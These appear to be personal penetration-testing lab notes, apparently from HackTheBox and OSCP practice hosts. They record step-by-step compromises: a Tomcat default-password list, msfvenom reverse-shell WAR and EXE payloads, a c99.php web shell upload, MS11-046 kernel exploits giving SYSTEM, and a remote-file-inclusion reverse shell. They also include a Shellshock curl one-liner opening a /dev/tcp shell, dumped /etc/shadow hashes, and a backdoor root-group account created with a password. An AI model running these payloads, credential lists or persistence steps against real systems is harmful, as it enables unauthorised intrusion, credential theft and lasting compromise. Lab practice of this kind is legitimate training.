Host: 10.10.10.95:8080
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:52.0) Gecko/20100101 Firefox/52.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: http://10.10.10.95:8080/
Connection: close
Upgrade-Insecure-Requests: 1
Authorization: Basic YWRtaW46YWRtaW4=




The password was on the main page : s3cret




admin:
admin:Password1
admin:admin
admin:j5Brn9
admin:password
admin:password1
admin:tomcat
both:tomcat
role1:role1
role1:tomcat
role:changethis
root:Password1
root:changethis
root:password
root:password1

## Page 44

root:r00t
root:root
root:toor
tomcat:
tomcat:Password1
tomcat:admin
tomcat:changethis
tomcat:password
tomcat:password1
tomcat:tomcat

Using the password s3cret with username tomcat

Logged in and uploaded a war file which was unpacked then accessed via browsere



msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.7 LPORT=1337 -f war > shell.war
Payload size: 1086 bytes
Final size of war file: 1086 bytes


root@kali:~/Documents/HTB# ls
runme.war shell.war
root@kali:~/Documents/HTB# jar -vxf shell.war
 created: WEB-INF/
inflated: WEB-INF/web.xml
inflated: asvbdhzil.jsp

## Page 45

10.11.1.73 -gemma
16 April 2018
17:25


IP : 10.11.1..73
//NMAP


 is up (0.15s latency).
Not shown: 981 filtered ports
PORT STATE SERVICE VERSION
135/tcp open msrpc        Microsoft Windows RPC
139/tcp open netbios-ssn Microsoft Windows netbios-ssn
445/tcp open microsoft-ds Microsoft Windows 7 - 10 microsoft-ds
(workgroup: WORKGROUP)
554/tcp open rtsp?
1100/tcp open rmiregistry Java RMI
2869/tcp open http       Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
3306/tcp open mysql?
3389/tcp open tcpwrapped
5357/tcp open http       Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
5800/tcp open vnc-http TightVNC (user: gamma; VNC TCP port: 5900)
5900/tcp open vnc        VNC (protocol 3.8)
8080/tcp open http       Apache httpd 2.4.9 ((Win32) PHP/5.5.12)
10243/tcp open http       Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49152/tcp open msrpc       Microsoft Windows RPC
49153/tcp open msrpc       Microsoft Windows RPC
49154/tcp open msrpc       Microsoft Windows RPC
49155/tcp open msrpc       Microsoft Windows RPC
49156/tcp open msrpc       Microsoft Windows RPC
49157/tcp open rmiregistry Java RMI
MAC Address: 00:50:56:89:56:CB (VMware)
Service Info: Host: GAMMA; OS: Windows; CPE: cpe:/o:microsoft:windows

Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at
https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 477.42 seconds
      Raw packets sent: 3148 (138.496KB) | Rcvd: 76 (6.576KB)

## Page 46

root@kali:~/Desktop#




The default logins are :
Username : admin@admin.bab
password = 012345678



From <http://en.ovidentia.org/index.php?tg=posts&flat=1&forum=7&thread=219&pos=>


Go to the upload function :

http://10.11.1.73:8080/php/index.php?tg=addons&idx=upload

Once logged in:
the files are uploaded to by default : C:\wamp\www\PHP


But I had to change the file size from zero to 100 so we can upload a backdoor


Changed the path to : C:\wamp\www\PHP\fileManager\collectives\tmp

## Page 47

/upload/fileManager/


Even though the upload failed but it will cache it and accessed the cached
which is a the "tmp" and managed to run it, this would not be possible if we
didn't change the path of the upload in the settings under the "sites

## Page 48

Because we can access the filemanager but cannot upload to \filemanager so
we need to create directories so we can access them.
It is kind of weird but after PHP/filemanager/collectives/tmp/tmp
The second "tmp" is for when the files are cached


The folder LFI access ;
http://10.11.1.73:8080/php/filemanager/
Then we create more directories




so i was able to create a folder in the file manager i will try to upload files to it .



//backdoor

## Page 49

#Created EXE reverse shell#

## Page 50

root@kali:~/Dropbox/OSCP/exploits# msfvenom -p
windows/shell_reverse_tcp LHOST=10.11.0.72 LPORT=1234 -f exe -o
windowsinline1234.exe
 root@kali:~/Dropbox/OSCP/exploits# msfvenom -p
windows/meterpreter/shell_reverse_tcp LHOST=10.11.0.72 LPORT=1234 -f exe
-o windowsinline1234-meter.exe


#Uploaded EXE through add/remove upload function #


if didn't work but it will still cache it which then we used c99.php to call the file
:) and it worked


change the file upload location and files :


site ->ovidentia - > file upload


it will work without any issues :)


the current 99 :


to get the exe reverse shell :


msfvenom -p windows/shell_reverse_tcp LHOST=10.11.0.72 LPORT=1234 -f
exe -o windowsinline1234-new.exe


then execute it via the link below :


http://10.11.1.73:8080/php/index.php?tg=addons&idx=upload
access it :


http://10.11.1.73:8080/php/filemanager/collectives/DG0/test/fileManager/col
lectives/DG0/tmp

## Page 51

we currently have SQL , refective and stored xxs == what damage we can do ?




the ports




port




Enumerating the windows machine :


o

Host Name:              GAMMA
OS Name:               Microsoft Windows 7 Professional
OS Version:            6.1.7601 Service Pack 1 Build 7601
OS Manufacturer:           Microsoft Corporation
OS Configuration:         Standalone Workstation
OS Build Type:          Multiprocessor Free
Registered Owner:          admin
Registered Organization:
Product ID:            00371-OEM-8992671-00407
Original Install Date: 12/31/2014, 5:50:35 AM
System Boot Time:          4/16/2018, 11:31:14 AM
System Manufacturer:         VMware, Inc.
System Model:            VMware Virtual Platform
System Type:            X86-based PC
Processor(s):          1 Processor(s) Installed.
                 [01]: x64 Family 6 Model 44 Stepping 2 GenuineIntel ~3458 Mhz

## Page 52

BIOS Version:          Phoenix Technologies LTD 6.00, 10/22/2013
Windows Directory:          C:\Windows
System Directory:         C:\Windows\system32
Boot Device:           \Device\HarddiskVolume1
System Locale:           en-us;English (United States)
Input Locale:         en-us;English (United States)
Time Zone:            (UTC-08:00) Pacific Time (US & Canada)
Total Physical Memory: 1,024 MB
Available Physical Memory: 438 MB
Virtual Memory: Max Size: 2,048 MB
Virtual Memory: Available: 572 MB
Virtual Memory: In Use: 1,476 MB
Page File Location(s): C:\pagefile.sys
Domain:             WORKGROUP
Logon Server:           \\GAMMA
Hotfix(s):         4 Hotfix(s) Installed.
               [01]: KB2534111
               [02]: KB3045171
               [03]: KB3124280
               [04]: KB976902
Network Card(s):          1 NIC(s) Installed.
               [01]: Intel(R) PRO/1000 MT Network Connection
                   Connection Name: Local Area Connection
                   DHCP Enabled: No
                   IP address(es)
                   [01]: 10.11.1.73

c:\wamp>hostname
hostname
gamma




accesschk.exe /accepteula -uwcqv "Authenticated Users" *


accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs “Authenticated Users” c:\

## Page 53

//weak service permissions

accesschk.exe –uwcqv *


possible exploits:

php 5.5.12
apache2.4.9
mysql 5.6.17
phpmyadmin

i686-w64-mingw32-gcc MS11-046.c -o MS11-046.exe -lws2_32

non of the exploits worked i am going to try : Icacls



NS :

What netstat and running programs there are ?

If powershell in installl do "powerup" or check powerver up is a rootkit in
powersploit toolkit
https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/Power
Up.ps1
Look at the programe files on the machine!

So I have run the below metasploit scripts and non of them seem to work but
goo for later on (lazy ways)



meterpreter > run post/multi/recon/local_exploit_suggester


[*] 10.11.1.73 - Collecting local exploits for x86/windows...
[*] 10.11.1.73 - 38 exploit checks are being tried...

## Page 54

[+] 10.11.1.73 - exploit/windows/local/ikeext_service: The target appears to be
vulnerable.
[+] 10.11.1.73 - exploit/windows/local/ms10_015_kitrap0d: The target service
is running, but could not be validated.
[+] 10.11.1.73 - exploit/windows/local/ms10_092_schelevator: The target
appears to be vulnerable.
[+] 10.11.1.73 - exploit/windows/local/ms14_058_track_popup_menu: The
target appears to be vulnerable.
[+] 10.11.1.73 - exploit/windows/local/ms15_004_tswbproxy: The target
service is running, but could not be validated.
[+] 10.11.1.73 - exploit/windows/local/ms15_051_client_copy_image: The
target appears to be vulnerable.
[+] 10.11.1.73 - exploit/windows/local/ms16_016_webdav: The target service
is running, but could not be validated.
[+] 10.11.1.73 -
exploit/windows/local/ms16_032_secondary_logon_handle_privesc: The
target service is running, but could not be validated.
meterpreter > run post/multi/recon/local_exploit_suggester
SHOWDESCRIPTION=true


[*] 10.11.1.73 - Collecting local exploits for x86/windows...
[*] 10.11.1.73 - 38 exploit checks are being tried...




The exploit worked which targets :

meterpreter > pwd
C:\wamp\www\PHP\fileManager\collectives\tmp
meterpreter > upload /root/Downloads/MS11_46_k8.exe
[*] uploading : /root/Downloads/MS11_46_k8.exe -> MS11_46_k8.exe
[*] uploaded : /root/Downloads/MS11_46_k8.exe -> MS11_46_k8.exe

## Page 55

meterpreter > upload /root/Downloads/MS11_46.exe
[-] Error running command upload: Errno::ENOENT No such file or directory @
rb_file_s_stat - /root/Downloads/MS11_46.exe
meterpreter > upload /root/Downloads/ms11-046.exe
[*] uploading : /root/Downloads/ms11-046.exe -> ms11-046.exe
[-] Error running command upload: Rex::TimeoutError Operation timed out.
meterpreter > upload /root/Downloads/ms11-046.exe
[*] uploading : /root/Downloads/ms11-046.exe -> ms11-046.exe
[*] uploaded : /root/Downloads/ms11-046.exe -> ms11-046.exe
meterpreter > shell
Process 296 created.
Channel 6 created.


Non above worked!


We need to google better so the machine is windows 7 sp1 x86 google that
and try all of the exploits,
The exploit that worked is the afd.sys MS11-046
But we need to google for the exe file instead of trying to compile it our self ,
the below links :

https://github.com/SecWiki/windows-kernel-exploits
List of complied exploits : https://github.com/AusJock/Privilege-
Escalation/tree/master/Windows



The cross compiling worked! So did the github make sure you use the correct
one " ms11-046.exe"



So there is bunch of exploits running around that is for windows sp1 , this is a
simple exploit but I didn't manage to get it coz I thought you couldn't cross
compile stuff but I managed to find an "exe" and also cross compile function .

## Page 56

//cross compile
root@kali:~/Downloads# i686-w64-mingw32-gcc 40564.c -lws2_32 -o
40564.exe
The above .c code was from the : https://www.exploit-
db.com/exploits/40564/




//SMB to copy files


C:\tmp>copy \\10.11.0.162\ROPNOP\40564.exe
copy \\10.11.0.162\ROPNOP\40564.exe
    1 file(s) copied.

C:\tmp>40564.exe
40564.exe

c:\Windows\System32>whoami
whoami
nt authority\system




C:\wamp\www\PHP\fileManager\collectives\tmp>40564.exe
40564.exe
c:\Windows\System32>whoami

## Page 57

whoami
nt authority\system
c:\Windows\System32>
c:\Windows\System32>whoami
whoami
nt authority\system

## Page 58

Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation. All rights reserved.


C:\wamp\www\PHP\fileManager\collectives\tmp>
C:\wamp\www\PHP\fileManager\collectives\tmp>
C:\wamp\www\PHP\fileManager\collectives\tmp>dir
Volume in drive C has no label.
Volume Serial Number is 4AA5-A4A6


Directory of C:\wamp\www\PHP\fileManager\collectives\tmp


04/17/2018 04:55 AM <DIR>             .
04/17/2018 04:55 AM <DIR>             ..
04/17/2018 04:16 AM          665,712 3vpji9mkiljr36kgrvs7h05e21_c99.php
04/17/2018 04:16 AM          73,802 3vpji9mkiljr36kgrvs7h05e21_shell-
4444.exe
04/17/2018 04:56 AM          112,815 ms11-046.exe
04/17/2018 04:55 AM          172,131 MS11_46_k8.exe
04/17/2018 04:42 AM               0 windows-privesc-check2.exe
        5 File(s)   1,024,460 bytes
        2 Dir(s) 1,443,676,160 bytes free


C:\wamp\www\PHP\fileManager\collectives\tmp>MS11_46_k8.exe
MS11_46_k8.exe
[>] ms11-046 Exploit
[*] Token system command
[*] command add user k8team k8team


C:\wamp\www\PHP\fileManager\collectives\tmp>ms11-046.exe
ms11-046.exe


c:\Windows\System32>id

## Page 59

id
'id' is not recognized as an internal or external command,
operable program or batch file.


c:\Windows\System32>getuid
getuid
'getuid' is not recognized as an internal or external command,
operable program or batch file.


c:\Windows\System32>whoami
whoami
nt authority\system


c:\Windows\System32>dir


Directory of c:\Users\admin\Desktop


05/06/2016 05:10 AM <DIR>             .
05/06/2016 05:10 AM <DIR>             ..
05/06/2016 05:10 AM               35 proof.txt
05/05/2016 07:49 AM            589 WampServer.lnk
         2 File(s)     624 bytes
         2 Dir(s) 1,443,131,392 bytes free


c:\Users\admin\Desktop>type proof.txt
type proof.txt
e18a24030ad7c23250b41c2fd257c71e


c:\Users\admin\Desktop>whoami
whoami
nt authority\system

## Page 60

c:\Users\admin\Desktop>




Check the exploit list here :

https://github.com/SecWiki/windows-kernel-exploits
List of complied exploits : https://github.com/AusJock/Privilege-
Escalation/tree/master/Windows




Also there is a git hub which has a lot of exploits that we can use if needed by
for the future :)


https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS11-046
https://github.com/SecWiki/windows-kernel-exploits/

I have learnt to enumerate and look at the most common exploits and use
linux to compile stuff.
The other thing is that use of c99.php to try and upload backdoor and then
upload other stuff to it, or execute commands :)




Pentesting scope
29 January 2018
16:38


  1. How many web applications are being assessed?
  2. How many login systems are being assessed?

## Page 61

3.  How many static pages are being assessed? (approximate)
  4.  How many dynamic pages are being assessed? (approximate)
  5.  Will the source code be made readily available?
  6.  Will there be any kind of documentation?
       1. If yes, what kind of documentation?
  7. Will static analysis be performed on this application?
  8. Does the client want fuzzing performed against this application?
  9. Does the client want role-based testing performed against this application?
  10. Does the client want credentialed scans of web applications performed?


https://blog.pentesterlab.com/scoping-f3547525f9df

http://www.pentest-standard.org/index.php/Pre-engagement




10.11.1.7
Tuesday, August 29, 2017
7:56 PM


nmap 10.11.1.7 --script=rdp-vuln-ms12-020.nse


//

starting Nmap 7.50 ( https://nmap.org ) at 2017-08-29 14:44 EDT
Stats: 0:00:02 elapsed; 0 hosts completed (1 up), 1 undergoing SYN
Stealth Scan
SYN Stealth Scan Timing: About 0.65% done
Nmap scan report for 10.11.1.7
Host is up (0.12s latency).
Not shown: 999 filtered ports
PORT STATE SERVICE
3389/tcp open ms-wbt-server
| rdp-vuln-ms12-020:
| VULNERABLE:
| MS12-020 Remote Desktop Protocol Denial Of Service
Vulnerability
| State: VULNERABLE

## Page 62

| IDs: CVE:CVE-2012-0152
| Risk factor: Medium CVSSv2: 4.3 (MEDIUM)
(AV:N/AC:M/Au:N/C:N/I:N/A:P)
|      Remote Desktop Protocol vulnerability that could allow
remote attackers to cause a denial of service.
|
| Disclosure date: 2012-03-13
| References:
|    https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2012-
0152
|    http://technet.microsoft.com/en-us/security/bulletin/ms12-
020
|
| MS12-020 Remote Desktop Protocol Remote Code Execution
Vulnerability
| State: VULNERABLE
| IDs: CVE:CVE-2012-0002
| Risk factor: High CVSSv2: 9.3 (HIGH)
(AV:N/AC:M/Au:N/C:C/I:C/A:C)
|      Remote Desktop Protocol vulnerability that could allow
remote attackers to execute arbitrary code on the targeted system.
|
| Disclosure date: 2012-03-13
| References:
|    http://technet.microsoft.com/en-us/security/bulletin/ms12-
020
|_ https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2012-
0002
MAC Address: 00:50:56:B8:7F:98 (VMware)

 2. The results of all TCP ports returned nothing :

root@kali:~/OBSERVER# nmap -p- 10.11.1.7 -T4 -vv

Starting Nmap 7.50 ( https://nmap.org ) at 2017-08-29 13:48 EDT

## Page 63

Initiating ARP Ping Scan at 13:48
Scanning 10.11.1.7 [1 port]
Completed ARP Ping Scan at 13:48, 0.22s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 13:48
Completed Parallel DNS resolution of 1 host. at 13:48, 0.04s elapsed
Initiating SYN Stealth Scan at 13:48
Scanning 10.11.1.7 [65535 ports]
Discovered open port 3389/tcp on 10.11.1.7
SYN Stealth Scan Timing: About 5.93% done; ETC: 13:57 (0:08:11
remaining)
Stats: 0:17:52 elapsed; 0 hosts completed (1 up), 1 undergoing SYN
Stealth Scan
SYN Stealth Scan Timing: About 45.75% done; ETC: 14:27 (0:21:11
remaining)
Stats: 0:17:53 elapsed; 0 hosts completed (1 up), 1 undergoing SYN
Stealth Scan
SYN Stealth Scan Timing: About 45.79% done; ETC: 14:27 (0:21:10
remaining)
SYN Stealth Scan Timing: About 54.97% done; ETC: 14:31 (0:19:12
remaining)

Nmap scan report for 10.11.1.7
Host is up, received arp-response (0.11s latency).
Scanned at 2017-08-29 13:48:34 EDT for 3089s
Not shown: 65534 filtered ports
Reason: 65534 no-responses
PORT STATE SERVICE          REASON
3389/tcp open ms-wbt-server syn-ack ttl 128
MAC Address: 00:50:56:B8:7F:98 (VMware)

Read data files from: /usr/bin/../share/nmap
Nmap done: 1 IP address (1 host up) scanned in 3089.18 seconds
     Raw packets sent: 133299 (5.865MB) | Rcvd: 2232 (98.108KB)

## Page 64

The machine is vulnerable to CVE-2012-0002. which is a windows
DOS attack.


//connected to the RDP
rdesktop 10.11.1.7

It showed to be a window XP machine but the NMAP OS print failed
to pick that up .

So the vulvierlity just crashes it no good


Port knocking ?

So only port 3389 is open.. So try to listen on that port .. Try to vn on that port .

Open wireshark and also arp scanner at the same time


Look at wireshark! Related to 10.11.1.229


306      Vmware_b8:7f:98        235.102430       Broadcast      ARP      60     Who has 10.11.1.229?
Tell 10.11.1.7




10.11.1.8
Sunday, September 3, 2017
2:22 PM


      So a basic NMAP was run :

## Page 65

We used service 80 to exploit :




Running Dirb


Running gobuster :

## Page 66

we didn't get much so we ran it again using the CGI wordlist


root@kali:~# gobuster -u http://10.11.1.71/ \
 -w /usr/share/seclists/Discovery/Web_Content/cgis.txt \
 -s '200,204,301,302,307,403,500' -e

## Page 67

//if not .CGI then you cannot use shellshock coz try to find a cgi-
  bin /admin if they are not usable then nothing you can do .

  Summary :

   We know
1. Web Application -
2. Web Technologies - PHP 5.5.9
3. Web Server - Apache httpd 2.0.52 (centos
4. SSH Service - OpenSSH 3.9
5. Database - MySQL (Not sure on the version)
6. OS -Centos or linux 2.6..28

  CUPS is not vulnerable to remote exploation you
  need to use it locally for privilege escalation.

  The 0x00strnig that is on the desktop/CPUs-remote.py is for
  local escaltion
  we currently need to find a remote exploit .

  NON worked for some reason I got a no route found, even my
  configuration was correct and the port was open on the target.

## Page 68

Tested the http://10.11.1.8/internal and looked at the source
code and I found that it is using /advanced_comment_system/

A bit of research and googling I found the ACS_path exploit (
http://www.securityfocus.com/bid/42964/exploit )

## Page 69

http://www.securityfocus.com/bid/42964/exploit

The exploit explained how to use it :

## Page 70

http://www.example.com/path/advanced_comment_system/in
dex.php?ACS_path=[shell.txt?]
http://www.example.com//advanced_comment_system/admin.
php?ACS_path=[shell.txt?]
http://www.securityfocus.com/bid/42964/exploit


So I used the above, this cane be seen below

http://10.11.1.8/internal/advanced_comment_system/index.ph
p?ACS_path=/etc/passwd%00

//example of the passwd file

     <div id="ACS_Comments_Container">
     root:x:0:0:root:/root:/bin/bash
     bin:x:1:1:bin:/bin:/sbin/nologin
     daemon:x:2:2:daemon:/sbin:/sbin/nologin
     adm:x:3:4:adm:/var/adm:/sbin/nologin
     lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
     sync:x:5:0:sync:/sbin:/bin/sync
     shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
     halt:x:7:0:halt:/sbin:/sbin/halt
     mail:x:8:12:mail:/var/spool/mail:/sbin/nologin
     news:x:9:13:news:/etc/news:/sbin/nologin
     uucp:x:10:14:uucp:/var/spool/uucp:/sbin/nologin
     operator:x:11:0:operator:/root:/sbin/nologin
     games:x:12:100:games:/usr/games:/sbin/nologin
     gopher:x:13:30:gopher:/var/gopher:/sbin/nologin
     ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin
     nobody:x:99:99:Nobody:/:/sbin/nologin
     dbus:x:81:81:System message bus:/:/sbin/nologin
     vcsa:x:69:69:virtual console memory owner:/dev:/sbin/nologin
     rpm:x:37:37::/var/lib/rpm:/sbin/nologin
     haldaemon:x:68:68:HAL daemon:/:/sbin/nologin
     netdump:x:34:34:Network Crash Dump user:/var/crash:/bin/bash
     nscd:x:28:28:NSCD Daemon:/:/sbin/nologin
     sshd:x:74:74:Privilege-separated SSH:/var/empty/sshd:/sbin/nologin
     rpc:x:32:32:Portmapper RPC user:/:/sbin/nologin
     mailnull:x:47:47::/var/spool/mqueue:/sbin/nologin
     smmsp:x:51:51::/var/spool/mqueue:/sbin/nologin
     rpcuser:x:29:29:RPC Service User:/var/lib/nfs:/sbin/nologin
     nfsnobody:x:65534:65534:Anonymous NFS User:/var/lib/nfs:/sbin/nologin
     pcap:x:77:77::/var/arpwatch:/sbin/nologin
     apache:x:48:48:Apache:/var/www:/sbin/nologin
     squid:x:23:23::/var/spool/squid:/sbin/nologin
     webalizer:x:67:67:Webalizer:/var/www/usage:/sbin/nologin

## Page 71

xfs:x:43:43:X Font Server:/etc/X11/fs:/sbin/nologin
     ntp:x:38:38::/etc/ntp:/sbin/nologin
     mysql:x:27:27:MySQL Server:/var/lib/mysql:/bin/bash
     root:x:0:0:root:/root:/bin/bash
     bin:x:1:1:bin:/bin:/sbin/nologin
     daemon:x:2:2:daemon:/sbin:/sbin/nologin
     adm:x:3:4:adm:/var/adm:/sbin/nologin
     lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
     sync:x:5:0:sync:/sbin:/bin/sync
     shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
     halt:x:7:0:halt:/sbin:/sbin/halt
     mail:x:8:12:mail:/var/spool/mail:/sbin/nologin
     news:x:9:13:news:/etc/news:/sbin/nologin
     uucp:x:10:14:uucp:/var/spool/uucp:/sbin/nologin
     operator:x:11:0:operator:/root:/sbin/nologin
     games:x:12:100:games:/usr/games:/sbin/nologin
     gopher:x:13:30:gopher:/var/gopher:/sbin/nologin
     ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin
     nobody:x:99:99:Nobody:/:/sbin/nologin
     dbus:x:81:81:System message bus:/:/sbin/nologin
     vcsa:x:69:69:virtual console memory owner:/dev:/sbin/nologin
     rpm:x:37:37::/var/lib/rpm:/sbin/nologin
     haldaemon:x:68:68:HAL daemon:/:/sbin/nologin
     netdump:x:34:34:Network Crash Dump user:/var/crash:/bin/bash
     nscd:x:28:28:NSCD Daemon:/:/sbin/nologin
     sshd:x:74:74:Privilege-separated SSH:/var/empty/sshd:/sbin/nologin
     rpc:x:32:32:Portmapper RPC user:/:/sbin/nologin
     mailnull:x:47:47::/var/spool/mqueue:/sbin/nologin
     smmsp:x:51:51::/var/spool/mqueue:/sbin/nologin
     rpcuser:x:29:29:RPC Service User:/var/lib/nfs:/sbin/nologin
     nfsnobody:x:65534:65534:Anonymous NFS User:/var/lib/nfs:/sbin/nologin
     pcap:x:77:77::/var/arpwatch:/sbin/nologin
     apache:x:48:48:Apache:/var/www:/sbin/nologin
     squid:x:23:23::/var/spool/squid:/sbin/nologin
     webalizer:x:67:67:Webalizer:/var/www/usage:/sbin/nologin
     xfs:x:43:43:X Font Server:/etc/X11/fs:/sbin/nologin
     ntp:x:38:38::/etc/ntp:/sbin/nologin
     mysql:x:27:27:MySQL Server:/var/lib/mysql:/bin/bash
      <h1></h1>
        <div id="ACS_Comments" style="display:none;">
        </div>
      <div id="ACS_Comment_LeaveAComment">
        <h1></h1>

After looking at the source code for the http://10.11.1.8/internal
, I discovered the ACS vulnerability and so I have created a
reverse-shell.php to be called .

http://10.11.1.8/internal/advanced_comment_system/index.php?ACS_path=http://10.11.0.7
1/php-reverse-shell.php?

## Page 72

This worked after I disabled PHP on my machine due to the
reverse shell being ran by me instead of being passed as text to
the victim,

       sudo a2dismod php5

Managed to get a reverse shell




I need to read the RFI remote reverse shell

I have tried to use dirty cow as it is on 2.6 version however I
could not ./ execute anything and also gcc is not installed on
that machine , look at other options such as Linux version . The
current Linux version 2.6.9-90.EL i686. Using the exploit 9545,
which was compiled on my machine was used , the file was
complied using the flags for based 32, the file was transferred
from my machine to the victim.

gcc -m32 -Wl,--hash-style=both -o 9545_new 9545.c

## Page 73

Trying dirty cow as well.

## Page 74

So I managed to get over that by the permission by changing the
permission by "chmod 777" and then retried the exploit,
however using the "python -c 'import pty;pty.spawn("/bin/bash")' "
gave me a real shell. This is due to getting failed tty why and other
issues with the current reverse shell bash provided.
And got the proof.txt and also created an account for just fun times
:)

## Page 75

The shadow file:

cat /etc/shadow
root:$1$2xFdVkZ.$qezz2fIJmpMkAX8QaNt/h/:16902:0:99999:7:::

## Page 76

bin:*:14503:0:99999:7:::
daemon:*:14503:0:99999:7:::
adm:*:14503:0:99999:7:::
lp:*:14503:0:99999:7:::
sync:*:14503:0:99999:7:::
shutdown:*:14503:0:99999:7:::
halt:*:14503:0:99999:7:::
mail:*:14503:0:99999:7:::
news:*:14503:0:99999:7:::
uucp:*:14503:0:99999:7:::
operator:*:14503:0:99999:7:::
games:*:14503:0:99999:7:::
gopher:*:14503:0:99999:7:::
ftp:*:14503:0:99999:7:::
nobody:*:14503:0:99999:7:::
dbus:!!:14503:0:99999:7:::
vcsa:!!:14503:0:99999:7:::
rpm:!!:14503:0:99999:7:::
haldaemon:!!:14503:0:99999:7:::
netdump:!!:14503:0:99999:7:::
nscd:!!:14503:0:99999:7:::
sshd:!!:14503:0:99999:7:::
rpc:!!:14503:0:99999:7:::
mailnull:!!:14503:0:99999:7:::
smmsp:!!:14503:0:99999:7:::
rpcuser:!!:14503:0:99999:7:::
nfsnobody:!!:14503:0:99999:7:::
pcap:!!:14503:0:99999:7:::
apache:!!:14503:0:99999:7:::
squid:!!:14503:0:99999:7:::
webalizer:!!:14503:0:99999:7:::
xfs:!!:14503:0:99999:7:::
ntp:!!:14503:0:99999:7:::
mysql:!!:14503::::::
behnam:$1$.VIXsMgw$rnXv7huztxowboLYdmw8n/:17415:0:99999:7:::
sh-3.00#
*******Passwd*************
cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
adm:x:3:4:adm:/var/adm:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/spool/mail:/sbin/nologin
news:x:9:13:news:/etc/news:/sbin/nologin
uucp:x:10:14:uucp:/var/spool/uucp:/sbin/nologin
operator:x:11:0:operator:/root:/sbin/nologin
games:x:12:100:games:/usr/games:/sbin/nologin

## Page 77

gopher:x:13:30:gopher:/var/gopher:/sbin/nologin
ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin
nobody:x:99:99:Nobody:/:/sbin/nologin
dbus:x:81:81:System message bus:/:/sbin/nologin
vcsa:x:69:69:virtual console memory owner:/dev:/sbin/nologin
rpm:x:37:37::/var/lib/rpm:/sbin/nologin
haldaemon:x:68:68:HAL daemon:/:/sbin/nologin
netdump:x:34:34:Network Crash Dump user:/var/crash:/bin/bash
nscd:x:28:28:NSCD Daemon:/:/sbin/nologin
sshd:x:74:74:Privilege-separated SSH:/var/empty/sshd:/sbin/nologin
rpc:x:32:32:Portmapper RPC user:/:/sbin/nologin
mailnull:x:47:47::/var/spool/mqueue:/sbin/nologin
smmsp:x:51:51::/var/spool/mqueue:/sbin/nologin
rpcuser:x:29:29:RPC Service User:/var/lib/nfs:/sbin/nologin
nfsnobody:x:65534:65534:Anonymous NFS User:/var/lib/nfs:/sbin/nologin
pcap:x:77:77::/var/arpwatch:/sbin/nologin
apache:x:48:48:Apache:/var/www:/sbin/nologin
squid:x:23:23::/var/spool/squid:/sbin/nologin
webalizer:x:67:67:Webalizer:/var/www/usage:/sbin/nologin
xfs:x:43:43:X Font Server:/etc/X11/fs:/sbin/nologin
ntp:x:38:38::/etc/ntp:/sbin/nologin
mysql:x:27:27:MySQL Server:/var/lib/mysql:/bin/bash
behnam:x:500:500::/home/behnam:/bin/bash
sh-3.00#

## Page 78

curl -A "() { ignored; }; echo Content-Type: text/plain ; echo ; echo ;
/bin/bash -i >& /dev/tcp/<attacker_ip>/443 0>&1"
http://<victim_ip/cgi-bin/vulnerable.cgi
sh-3.00# cat proof.txt
cat proof.txt
f56a325ef00d4553a4046b7eacc5d667
sh-3.00# md5sum proof.txt
md5sum proof.txt
f368425f66c84f837c584527a9b05219 proof.txt
sh-3.00#

Created an account on ssh

root@kali:/var/www/html/dirty# ssh iran@10.11.1.8
iran@10.11.1.8's password:
[iran@phoenix ~]$ id
uid=502(iran) gid=502(iran) groups=0(root),502(iran)
[iran@phoenix ~]$ ls
[iran@phoenix ~]$ cd /root
[iran@phoenix root]$ ls
anaconda-ks.cfg install.log install.log.syslog mbox  proof.txt
[iran@phoenix root]$
[iran@phoenix root]$




[root@phoenix ..]# useradd -G root behnam
 useradd -G root behnam
useradd: user behnam exists
[root@phoenix ..]# groupadd root
groupadd root
groupadd: group root exists
[root@phoenix ..]# useradd -G root behnma
useradd -G root behnma
[root@phoenix ..]#

[root@phoenix ..]# useradd -G root iran
useradd -G root iran
[root@phoenix ..]# passwd iran
passwd iran
Changing password for user iran.
New UNIX password: iranianking@/

Retype new UNIX password: iranianking@/

passwd: all authentication tokens updated successfully.
[root@phoenix ..]#

## Page 79

To




10.11.1.5
Thursday, August 24, 2017
10:35 PM


Enumerated the ports

I use the port 135


root@kali:/usr/share/nmap/scripts# nmap 10.11.1.5 -p 139 --script=broadcast-netbios-master-
browser.nse

Starting Nmap 7.50 ( https://nmap.org ) at 2017-08-24 16:43 EDT
Pre-scan script results:
| broadcast-netbios-master-browser:
|_ip server domain
Nmap scan report for 10.11.1.5
Host is up (0.11s latency).

PORT STATE SERVICE
139/tcp open netbios-ssn
MAC Address: 00:50:56:B8:2F:F5 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 5.85 seconds
root@kali:/usr/share/nmap/scripts#


The exploit used as it has a netbios on window xp machine

Meta sploit explolit ms03_026_dcom




Cracking the password for alice is : aliceishere

## Page 80

Flag: ed20b785808f615be2c588ed925b18ce




10.11.1.10
